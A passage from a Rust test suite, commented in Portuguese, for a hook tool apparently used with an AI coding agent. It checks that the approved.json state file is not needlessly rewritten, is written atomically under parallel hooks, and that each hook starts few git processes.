    assert_eq!(fs::read_to_string(accepted_file(&r)).unwrap(), before);
}

/// Sem nada mudado, nenhum gancho regrava o approved.json (nem o `bless` repetido).
#[test]
fn approved_state_medium_nothing_changed_nothing_rewritten() {
    let (r, m) = (git_repo("appr-quiet"), matt_all("appr-quiet-m"));
    cfg(&r, HOOK_MAP);
    accept(&r, &["hooks.fmt"]);
    assert_eq!(terminal(&r, &m, "true", false), "");
    let stamp = |p: &Path| (fs::read(p).unwrap(), fs::metadata(p).unwrap().modified().unwrap());
    let first = stamp(&approved_file(&r));
    std::thread::sleep(std::time::Duration::from_millis(30));
    for event in ["UserPromptSubmit", "Stop", "SessionStart"] {
        hook_event(&r, &m, event, serde_json::json!({"prompt":"oi"}));
        assert!(terminal(&r, &m, "ls", false).is_empty());
    }
    owner_approved(&r, "fullchico apply");
    owner_approved(&r, "fullchico registry --save");
    assert_eq!(stamp(&approved_file(&r)), first, "o approved.json não foi regravado");
}

/// Ganchos em paralelo: o approved.json é gravado por arquivo temporário e `rename`; nenhum leitor vê o arquivo pela metade.
#[test]
fn approved_state_worst_parallel_hooks_never_expose_a_half_written_file() {
    let (r, m) = (git_repo("appr-par"), matt_all("appr-par-m"));
    cfg(&r, HOOK_MAP);
    accept(&r, &["hooks.fmt"]);
    assert_eq!(terminal(&r, &m, "true", false), "");
    let file = approved_file(&r);
    let stop = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
    let reader = {
        let (stop, file) = (stop.clone(), file.clone());
        std::thread::spawn(move || {
            let mut bad = vec![];
            while !stop.load(std::sync::atomic::Ordering::SeqCst) {
                if let Ok(t) = fs::read_to_string(&file) {
                    if serde_json::from_str::<serde_json::Value>(&t).is_err() {
                        bad.push(t);
                    }
                }
            }
            bad
        })
    };
    for round in 0..4 {
        // o mapa muda fora do `loop` a cada rodada: cada gancho regrava o último mapa bom
        cfg(&r, &HOOK_MAP.replace("npm run fmt", &format!("npm run fmt{round}")));
        let hooks: Vec<_> = (0..6)
            .map(|i| {
                let (r, m) = (r.clone(), m.clone());
                std::thread::spawn(move || hook_event(&r, &m, "UserPromptSubmit", serde_json::json!({"prompt": format!("oi {i}")})))
            })
            .collect();
        for h in hooks {
            assert!(!h.join().unwrap().contains("fora do prompt"));
        }
    }
    stop.store(true, std::sync::atomic::Ordering::SeqCst);
    let bad = reader.join().unwrap();
    assert!(bad.is_empty(), "o leitor viu arquivo pela metade: {bad:?}");
    assert!(serde_json::from_str::<serde_json::Value>(&fs::read_to_string(&file).unwrap()).is_ok());
}

/// Quantos `git` cada gancho dispara num projeto com estado aprovado. Antes (2abadff): Pre 13, Post 27, UserPromptSubmit 29, Stop 34,
/// com 10 a 25 `rev-parse --git-common-dir` por gancho; agora o diretório comum é perguntado uma vez por gancho.
#[test]
fn performance_medium_hooks_spawn_few_git_processes() {
    let (r, m) = (git_repo("perf-git"), matt_all("perf-git-m"));
    cfg(&r, HOOK_MAP);
    accept(&r, &["hooks.fmt"]);
    assert_eq!(terminal(&r, &m, "true", false), "");
    let (path, log) = counting_git("perf-git");
    let bash = serde_json::json!({"tool_name":"Bash","tool_input":{"command":"ls"}});
    for (event, extra, ceiling) in [
        ("PreToolUse", bash.clone(), 6),
        ("PostToolUse", bash, 14),
        ("UserPromptSubmit", serde_json::json!({"prompt":"oi"}), 9),
        ("Stop", serde_json::json!({}), 12),
    ] {
        let n = git_calls(&r, &m, &path, &log, event, extra);
        let common = fs::read_to_string(&log).unwrap_or_default().lines().filter(|l| l.starts_with("rev-parse --git-common-dir")).count();
        assert_eq!(common, 1, "{event}: o diretório comum é perguntado uma vez por gancho");
        assert!(n <= ceiling, "{event}: {n} chamadas ao git (teto {ceiling})");
    }
}
